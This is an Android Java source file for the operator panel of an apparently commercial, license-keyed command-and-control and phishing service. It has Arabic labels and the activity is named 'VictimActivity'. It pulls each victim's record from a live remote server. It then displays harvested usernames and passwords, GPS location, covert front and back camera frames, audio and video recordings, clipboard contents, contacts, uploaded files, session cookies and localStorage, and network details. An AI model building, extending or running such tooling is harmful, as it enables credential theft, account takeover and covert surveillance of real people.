package com.panel.c2;

import android.content.Intent;
import android.graphics.BitmapFactory;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Base64;
import android.view.Gravity;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Iterator;
import java.util.Locale;

public class VictimActivity extends AppCompatActivity {
    private static final String SERVER = "https://seh-2.onrender.com";
    private final Handler ui = new Handler(Looper.getMainLooper());
    private String victimId;

    private TextView vTitle, vTime, vCreds, vLoc, vMeta;
    private LinearLayout imagesContainer;
    private LinearLayout rootView;
    private Button mapBtn;

    private String getLicenseKey() {
        return getSharedPreferences("panel", MODE_PRIVATE)
                .getString("license_key", "").trim().toUpperCase().replaceAll("[^A-Z0-9-]", "");
    }

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        victimId = getIntent().getStringExtra("id");
        if (victimId == null) { finish(); return; }

        if (getLicenseKey().isEmpty()) {
            startActivity(new Intent(this, ActivationActivity.class));
            finish();
            return;
        }

        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(Color.parseColor("#07070A"));

        rootView = new LinearLayout(this);
        rootView.setOrientation(LinearLayout.VERTICAL);
        rootView.setPadding(44, 56, 44, 80);

        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        header.setGravity(Gravity.CENTER_VERTICAL);

        GradientDrawable backBg = new GradientDrawable();
        backBg.setColor(Color.parseColor("#1A1A24"));
        backBg.setCornerRadius(20);

        Button backBtn = new Button(this);
        backBtn.setText("رجوع");
        backBtn.setTextColor(Color.WHITE);
        backBtn.setTextSize(13);
        backBtn.setBackground(backBg);
        backBtn.setPadding(30, 0, 30, 0);
        backBtn.setOnClickListener(v -> finish());
        header.addView(backBtn);

        vTitle = new TextView(this);
        vTitle.setText("  ضحية");
        vTitle.setTextColor(Color.WHITE);
        vTitle.setTextSize(20);
        vTitle.setTypeface(null, Typeface.BOLD);
        vTitle.setLayoutParams(new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1));
        header.addView(vTitle);

        rootView.addView(header);

        vTime = new TextView(this);
        vTime.setTextColor(Color.parseColor("#6C6C7A"));
        vTime.setTextSize(12);
        vTime.setPadding(0, 12, 0, 24);
        rootView.addView(vTime);

        LinearLayout imgCard = makeCard();
        imgCard.addView(makeLabel("الصور"));
        imagesContainer = new LinearLayout(this);
        imagesContainer.setOrientation(LinearLayout.VERTICAL);
        imgCard.addView(imagesContainer);
        rootView.addView(imgCard);

        LinearLayout credsCard = makeCard();
        credsCard.addView(makeLabel("بيانات الاعتماد"));
        vCreds = new TextView(this);
        vCreds.setTextColor(Color.WHITE);
        vCreds.setTextSize(14);
        credsCard.addView(vCreds);
        rootView.addView(credsCard);

        LinearLayout locCard = makeCard();
        locCard.addView(makeLabel("الموقع"));
        vLoc = new TextView(this);
        vLoc.setTextColor(Color.WHITE);
        vLoc.setTextSize(14);
        locCard.addView(vLoc);

        GradientDrawable mapBg = new GradientDrawable();
        mapBg.setColor(Color.parseColor("#0A84FF"));
        mapBg.setCornerRadius(20);

        mapBtn = new Button(this);
        mapBtn.setText("فتح في الخرائط");
        mapBtn.setBackground(mapBg);
        mapBtn.setTextColor(Color.WHITE);
        mapBtn.setTextSize(13);
        mapBtn.setTypeface(null, Typeface.BOLD);
        mapBtn.setOnClickListener(v -> openMap());
        LinearLayout.LayoutParams mlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        mlp.setMargins(0, 16, 0, 0);
        mapBtn.setLayoutParams(mlp);
        locCard.addView(mapBtn);
        rootView.addView(locCard);

        LinearLayout metaCard = makeCard();
        metaCard.addView(makeLabel("معلومات الجهاز"));
        vMeta = new TextView(this);
        vMeta.setTextColor(Color.WHITE);
        vMeta.setTextSize(13);
        metaCard.addView(vMeta);
        rootView.addView(metaCard);

        scroll.addView(rootView);
        setContentView(scroll);

        load();
    }

    private LinearLayout makeCard() {
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#111116"));
        bg.setCornerRadius(32);
        bg.setStroke(1, Color.parseColor("#1E1E28"));

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(bg);
        card.setPadding(32, 32, 32, 32);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.setMargins(0, 0, 0, 20);
        card.setLayoutParams(lp);
        return card;
    }

    private TextView makeLabel(String text) {
        TextView tv = new TextView(this);
        tv.setText(text);
        tv.setTextColor(Color.parseColor("#0A84FF"));
        tv.setTextSize(14);
        tv.setTypeface(null, Typeface.BOLD);
        tv.setPadding(0, 0, 0, 16);
        return tv;
    }

    private void load() {
        new Thread(() -> {
            try {
                String licenseKey = getLicenseKey();
                if (licenseKey.isEmpty()) {
                    ui.post(() -> vTitle.setText("المفتاح غير موجود"));
                    return;
                }

                String urlStr = SERVER + "/api/victim/" + victimId + "?key=" + URLEncoder.encode(licenseKey, "UTF-8");
                HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
                c.setRequestMethod("GET");
                c.setConnectTimeout(15000);
                c.setReadTimeout(15000);

                int code = c.getResponseCode();
                if (code != 200) {
                    ui.post(() -> vTitle.setText("خطأ في الاتصال (" + code + ")"));
                    return;
                }

                BufferedReader r = new BufferedReader(
                        new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = r.readLine()) != null) sb.append(line);
                r.close();

                JSONObject v = new JSONObject(sb.toString());
                ui.post(() -> render(v));
            } catch (Exception e) {
                ui.post(() -> vTitle.setText("خطأ: " + e.getMessage()));
            }
        }).start();
    }

    private void render(JSONObject v) {
        try {
            vTitle.setText("  ضحية " + v.getString("id"));

            long created = v.optLong("created", System.currentTimeMillis());
            vTime.setText("التاريخ: " + new SimpleDateFormat("dd/MM HH:mm", Locale.getDefault())
                    .format(new Date(created)));

            JSONArray creds = v.optJSONArray("creds");
            StringBuilder cb = new StringBuilder();
            if (creds != null && creds.length() > 0) {
                for (int i = 0; i < creds.length(); i++) {
                    JSONObject c = creds.getJSONObject(i);
                    cb.append("User: ").append(c.optString("u", "-")).append("\n");
                    cb.append("Pass: ").append(c.optString("p", "-")).append("\n\n");
                }
            } else {
                cb.append("لا توجد بيانات");
            }
            vCreds.setText(cb.toString().trim());

            JSONObject loc = v.optJSONObject("location");
            if (loc != null) {
                vLoc.setText("lat: " + loc.optDouble("lat")
                        + "\nlon: " + loc.optDouble("lon")
                        + "\ndacc: " + loc.optDouble("acc", 0) + "m"
                        + "\nsource: " + loc.optString("source", "gps"));
                mapBtn.setVisibility(Button.VISIBLE);
            } else {
                vLoc.setText("لا يوجد موقع");
                mapBtn.setVisibility(Button.GONE);
            }

            JSONArray meta = v.optJSONArray("meta");
            StringBuilder mb = new StringBuilder();
            if (meta != null && meta.length() > 0) {
                JSONObject m = meta.getJSONObject(meta.length() - 1);
                mb.append("UA: ").append(m.optString("ua", "-")).append("\n\n");
                mb.append("Lang: ").append(m.optString("lang", "-")).append("\n");
                mb.append("Screen: ").append(m.optString("screen", "-")).append("\n");
                mb.append("TZ: ").append(m.optString("tz", "-")).append("\n");
                mb.append("Platform: ").append(m.optString("platform", "-"));
            } else {
                mb.append("لا توجد معلومات");
            }
            vMeta.setText(mb.toString());

            // Audio
            if (v.has("audio") && !v.isNull("audio")) {
                JSONObject audio = v.getJSONObject("audio");
                String data = audio.optString("data", "");
                if (!data.isEmpty()) {
                    LinearLayout audioCard = makeCard();
                    audioCard.addView(makeLabel("تسجيل صوتي (" + audio.optInt("duration", 0) + " ثانية)"));

                    GradientDrawable playBg = new GradientDrawable();
                    playBg.setColor(Color.parseColor("#FF6B8B"));
                    playBg.setCornerRadius(20);

                    Button playBtn = new Button(this);
                    playBtn.setText("تشغيل الصوت");
                    playBtn.setBackground(playBg);
                    playBtn.setTextColor(Color.WHITE);
                    playBtn.setTextSize(13);
                    playBtn.setTypeface(null, Typeface.BOLD);

                    final String audioData = data;
                    playBtn.setOnClickListener(av -> {
                        try {
                            String b64 = audioData.replaceFirst("^data:audio/\\w+;base64,", "");
                            byte[] bytes = Base64.decode(b64, Base64.DEFAULT);
                            File f = new File(getCacheDir(), "audio.webm");
                            FileOutputStream fos = new FileOutputStream(f);
                            fos.write(bytes);
                            fos.close();
                            Uri uri = Uri.fromFile(f);
                            Intent intent = new Intent(Intent.ACTION_VIEW);
                            intent.setDataAndType(uri, "audio/webm");
                            startActivity(intent);
                        } catch (Exception e) { e.printStackTrace(); }
                    });
                    audioCard.addView(playBtn);
                    rootView.addView(audioCard);
                }
            }

            // Video
            if (v.has("video") && !v.isNull("video")) {
                JSONObject video = v.getJSONObject("video");
                String data = video.optString("data", "");
                if (!data.isEmpty()) {
                    LinearLayout videoCard = makeCard();
                    videoCard.addView(makeLabel("تسجيل فيديو (" + video.optInt("duration", 0) + " ثانية)"));

                    GradientDrawable playBg = new GradientDrawable();
                    playBg.setColor(Color.parseColor("#E74C3C"));
                    playBg.setCornerRadius(20);

                    Button playBtn = new Button(this);
                    playBtn.setText("تشغيل الفيديو");
                    playBtn.setBackground(playBg);
                    playBtn.setTextColor(Color.WHITE);
                    playBtn.setTextSize(13);
                    playBtn.setTypeface(null, Typeface.BOLD);

                    final String videoData = data;
                    playBtn.setOnClickListener(vv -> {
                        try {
                            String b64 = videoData.replaceFirst("^data:video/\\w+;base64,", "");
                            byte[] bytes = Base64.decode(b64, Base64.DEFAULT);
                            File f = new File(getCacheDir(), "video.webm");
                            FileOutputStream fos = new FileOutputStream(f);
                            fos.write(bytes);
                            fos.close();
                            Uri uri = Uri.fromFile(f);
                            Intent intent = new Intent(Intent.ACTION_VIEW);
                            intent.setDataAndType(uri, "video/webm");
                            startActivity(intent);
                        } catch (Exception e) { e.printStackTrace(); }
                    });
                    videoCard.addView(playBtn);
                    rootView.addView(videoCard);
                }
            }

            // Clipboard
            if (v.has("clipboard") && !v.isNull("clipboard")) {
                JSONObject clip = v.getJSONObject("clipboard");
                LinearLayout clipCard = makeCard();
                clipCard.addView(makeLabel("محتوى الحافظة"));
                TextView clipText = new TextView(this);
                clipText.setText(clip.optString("text", "(فارغ)"));
                clipText.setTextColor(Color.WHITE);
                clipText.setTextSize(13);
                clipText.setTextIsSelectable(true);
                clipCard.addView(clipText);
                rootView.addView(clipCard);
            }

            // Contacts
            if (v.has("contacts") && !v.isNull("contacts")) {
                JSONObject contacts = v.getJSONObject("contacts");
                JSONArray list = contacts.optJSONArray("list");
                if (list != null && list.length() > 0) {
                    LinearLayout contactsCard = makeCard();
                    contactsCard.addView(makeLabel("جهات الاتصال (" + list.length() + ")"));
                    StringBuilder ccb = new StringBuilder();
                    for (int i = 0; i < list.length(); i++) {
                        try {
                            JSONObject c = list.getJSONObject(i);
                            JSONArray names = c.optJSONArray("name");
                            JSONArray tels = c.optJSONArray("tel");
                            if (names != null && names.length() > 0) {
                                ccb.append("• ").append(names.getString(0));
                                if (tels != null && tels.length() > 0) {
                                    ccb.append(" - ").append(tels.getString(0));
                                }
                                ccb.append("\n");
                            }
                        } catch (Exception e) {}
                    }
                    TextView contactsText = new TextView(this);
                    contactsText.setText(ccb.toString());
                    contactsText.setTextColor(Color.WHITE);
                    contactsText.setTextSize(13);
                    contactsText.setTextIsSelectable(true);
                    contactsCard.addView(contactsText);
                    rootView.addView(contactsCard);
                }
            }

            // Files
            if (v.has("uploadedFiles") && !v.isNull("uploadedFiles")) {
                JSONArray files = v.optJSONArray("uploadedFiles");
                if (files != null && files.length() > 0) {
                    LinearLayout filesCard = makeCard();
                    filesCard.addView(makeLabel("الملفات المرفوعة (" + files.length() + ")"));
                    for (int i = 0; i < files.length(); i++) {
                        try {
                            JSONObject f = files.getJSONObject(i);
                            String origName = f.optString("originalName", "file");
                            int size = f.optInt("size", 0);
                            String data = f.optString("data", "");

                            LinearLayout fileRow = new LinearLayout(this);
                            fileRow.setOrientation(LinearLayout.HORIZONTAL);
                            fileRow.setGravity(Gravity.CENTER_VERTICAL);
                            fileRow.setPadding(0, 8, 0, 8);

                            TextView fileView = new TextView(this);
                            fileView.setText("📎 " + origName + "\n" + (size / 1024) + " KB");
                            fileView.setTextColor(Color.WHITE);
                            fileView.setTextSize(13);
                            fileView.setLayoutParams(new LinearLayout.LayoutParams(
                                    0, ViewGroup.LayoutParams.WRAP_CONTENT, 1));
                            fileRow.addView(fileView);

                            Button openBtn = new Button(this);
                            openBtn.setText("فتح");
                            openBtn.setTextSize(12);
                            openBtn.setTextColor(Color.WHITE);
                            GradientDrawable openBg = new GradientDrawable();
                            openBg.setColor(Color.parseColor("#0A84FF"));
                            openBg.setCornerRadius(16);
                            openBtn.setBackground(openBg);
                            openBtn.setPadding(24, 8, 24, 8);

                            final String fName = origName;
                            final String fData = data;
                            openBtn.setOnClickListener(fv -> openUploadedFile(fName, fData));
                            fileRow.addView(openBtn);

                            filesCard.addView(fileRow);
                        } catch (Exception e) {}
                    }
                    rootView.addView(filesCard);
                }
            }

            // Cookies
            if (v.has("cookies") && !v.isNull("cookies")) {
                JSONObject ck = v.getJSONObject("cookies");
                LinearLayout ckCard = makeCard();
                ckCard.addView(makeLabel("كوكيز + Local Storage"));

                StringBuilder ckText = new StringBuilder();
                String ckStr = ck.optString("cookies", "");
                if (!ckStr.isEmpty()) {
                    ckText.append("Cookies:\n").append(ckStr).append("\n\n");
                } else {
                    ckText.append("Cookies: (فارغ)\n\n");
                }

                JSONObject localS = ck.optJSONObject("localStorage");
                if (localS != null && localS.length() > 0) {
                    ckText.append("Local Storage (").append(localS.length()).append("):\n");
                    Iterator<String> keys = localS.keys();
                    int count = 0;
                    while (keys.hasNext() && count < 15) {
                        String k = keys.next();
                        String val = localS.optString(k, "");
                        if (val.length() > 100) val = val.substring(0, 100) + "...";
                        ckText.append("  • ").append(k).append(" = ").append(val).append("\n");
                        count++;
                    }
                }

                TextView ckView = new TextView(this);
                ckView.setText(ckText.toString().trim());
                ckView.setTextColor(Color.WHITE);
                ckView.setTextSize(12);
                ckView.setTextIsSelectable(true);
                ckCard.addView(ckView);
                rootView.addView(ckCard);
            }

            // WiFi
            if (v.has("wifi") && !v.isNull("wifi")) {
                JSONObject wifi = v.getJSONObject("wifi");
                LinearLayout wifiCard = makeCard();
                wifiCard.addView(makeLabel("شبكة الواي فاي"));

                StringBuilder wb = new StringBuilder();
                wb.append("Online: ").append(wifi.optBoolean("online", false) ? "نعم" : "لا").append("\n");

                JSONObject conn = wifi.optJSONObject("connection");
                if (conn != null) {
                    wb.append("Type: ").append(conn.optString("effectiveType", "-")).append("\n");
                    wb.append("Downlink: ").append(conn.optDouble("downlink", 0)).append(" Mbps\n");
                    wb.append("RTT: ").append(conn.optInt("rtt", 0)).append(" ms\n");
                }

                JSONObject battery = wifi.optJSONObject("battery");
                if (battery != null) {
                    wb.append("Battery: ").append((int)(battery.optDouble("level", 0) * 100)).append("%");
                    wb.append(" | ").append(battery.optBoolean("charging", false) ? "يشحن" : "لا يشحن").append("\n");
                }

                JSONArray ips = wifi.optJSONArray("localIPs");
                if (ips != null && ips.length() > 0) {
                    wb.append("Local IPs:\n");
                    for (int i = 0; i < ips.length(); i++) {
                        wb.append("  • ").append(ips.optString(i, "")).append("\n");
                    }
                }

                TextView wifiView = new TextView(this);
                wifiView.setText(wb.toString().trim());
                wifiView.setTextColor(Color.WHITE);
                wifiView.setTextSize(13);
                wifiCard.addView(wifiView);
                rootView.addView(wifiCard);
            }

            // Frames
            imagesContainer.removeAllViews();
            JSONArray frames = v.optJSONArray("frames");
            if (frames == null || frames.length() == 0) {
                TextView noImgs = new TextView(this);
                noImgs.setText("لا توجد صور");
                noImgs.setTextColor(Color.parseColor("#6C6C7A"));
                noImgs.setTextSize(13);
                imagesContainer.addView(noImgs);
                return;
            }

            for (int i = frames.length() - 1; i >= 0; i -= 2) {
                LinearLayout row = new LinearLayout(this);
                row.setOrientation(LinearLayout.HORIZONTAL);
                LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
                rlp.setMargins(0, 0, 0, 8);
                row.setLayoutParams(rlp);

                if (i >= 0) {
                    JSONObject f1 = frames.getJSONObject(i);
                    row.addView(makeImageBox(f1));
                }
                if (i - 1 >= 0) {
                    JSONObject f2 = frames.getJSONObject(i - 1);
                    row.addView(makeImageBox(f2));
                }
                imagesContainer.addView(row);
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private LinearLayout makeImageBox(JSONObject frame) {
        String data = frame.optString("data", "");
        String facing = frame.optString("facing", "front");
        long ts = frame.optLong("ts", 0);

        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1);
        lp.setMargins(4, 0, 4, 0);
        box.setLayoutParams(lp);

        TextView lbl = new TextView(this);
        lbl.setText((facing.equals("front") ? "أمامية" : "خلفية")
                + " - " + new SimpleDateFormat("HH:mm:ss", Locale.getDefault())
                .format(new Date(ts)));
        lbl.setTextColor(Color.parseColor("#6C6C7A"));
        lbl.setTextSize(10);
        lbl.setPadding(0, 0, 0, 4);
        box.addView(lbl);

        ImageView iv = new ImageView(this);
        iv.setLayoutParams(new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 400));
        iv.setScaleType(ImageView.ScaleType.CENTER_CROP);
        iv.setBackgroundColor(Color.parseColor("#000000"));
        box.addView(iv);

        if (!data.isEmpty()) {
            try {
                String b64 = data.replaceFirst("^data:image/\\w+;base64,", "");
                byte[] imgBytes = Base64.decode(b64, Base64.DEFAULT);
                iv.setImageBitmap(BitmapFactory.decodeByteArray(imgBytes, 0, imgBytes.length));
            } catch (Exception e) { e.printStackTrace(); }
        }

        return box;
    }

    private void openUploadedFile(String fileName, String base64Data) {
        if (base64Data == null || base64Data.isEmpty()) {
            android.widget.Toast.makeText(this, "لا توجد بيانات", android.widget.Toast.LENGTH_SHORT).show();
            return;
        }

        try {
            String b64 = base64Data.replaceFirst("^data:[^;]+;base64,", "");
            byte[] bytes = Base64.decode(b64, Base64.DEFAULT);

            if (fileName.toLowerCase().endsWith(".jpg") ||
                fileName.toLowerCase().endsWith(".jpeg") ||
                fileName.toLowerCase().endsWith(".png") ||
                fileName.toLowerCase().endsWith(".gif") ||
                fileName.toLowerCase().endsWith(".webp")) {

                android.app.AlertDialog.Builder builder = new android.app.AlertDialog.Builder(this);
                builder.setTitle(fileName);

                ImageView imgView = new ImageView(this);
                imgView.setImageBitmap(BitmapFactory.decodeByteArray(bytes, 0, bytes.length));
                imgView.setAdjustViewBounds(true);
                imgView.setLayoutParams(new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));
                builder.setView(imgView);

                builder.setPositiveButton("إغلاق", null);
                builder.setNegativeButton("فتح في المعرض", (d, w) -> openExternal(fileName, bytes));
                builder.show();
            } else {
                openExternal(fileName, bytes);
            }
        } catch (Exception e) {
            android.widget.Toast.makeText(this,
                    "خطأ في فتح الملف: " + e.getMessage(),
                    android.widget.Toast.LENGTH_LONG).show();
        }
    }

    private void openExternal(String fileName, byte[] bytes) {
        try {
            File file = new File(getCacheDir(), fileName);
            FileOutputStream fos = new FileOutputStream(file);
            fos.write(bytes);
            fos.close();

            Uri uri = Uri.fromFile(file);
            Intent intent = new Intent(Intent.ACTION_VIEW);

            String lower = fileName.toLowerCase();
            if (lower.endsWith(".jpg") || lower.endsWith(".jpeg")) {
                intent.setDataAndType(uri, "image/jpeg");
            } else if (lower.endsWith(".png")) {
                intent.setDataAndType(uri, "image/png");
            } else if (lower.endsWith(".pdf")) {
                intent.setDataAndType(uri, "application/pdf");
            } else if (lower.endsWith(".mp4")) {
                intent.setDataAndType(uri, "video/mp4");
            } else if (lower.endsWith(".mp3")) {
                intent.setDataAndType(uri, "audio/mpeg");
            } else {
                intent.setDataAndType(uri, "*/*");
            }

            intent.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
            startActivity(Intent.createChooser(intent, "فتح بـ"));

        } catch (Exception e) {
            android.widget.Toast.makeText(this,
                    "لا يوجد تطبيق لفتح هذا الملف",
                    android.widget.Toast.LENGTH_SHORT).show();
        }
    }

    private void openMap() {
        new Thread(() -> {
            try {
                String licenseKey = getLicenseKey();
                String urlStr = SERVER + "/api/victim/" + victimId + "?key=" + URLEncoder.encode(licenseKey, "UTF-8");
                HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
                c.setRequestMethod("GET");
                c.setConnectTimeout(10000);
                c.setReadTimeout(10000);

                BufferedReader r = new BufferedReader(
                        new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = r.readLine()) != null) sb.append(line);
                r.close();

                JSONObject v = new JSONObject(sb.toString());
                JSONObject loc = v.optJSONObject("location");
                if (loc == null) return;
                double lat = loc.optDouble("lat");
                double lon = loc.optDouble("lon");
                ui.post(() -> {
                    Uri uri = Uri.parse("geo:" + lat + "," + lon + "?q=" + lat + "," + lon);
                    startActivity(new Intent(Intent.ACTION_VIEW, uri));
                });
            } catch (Exception e) { e.printStackTrace(); }
        }).start();
    }
}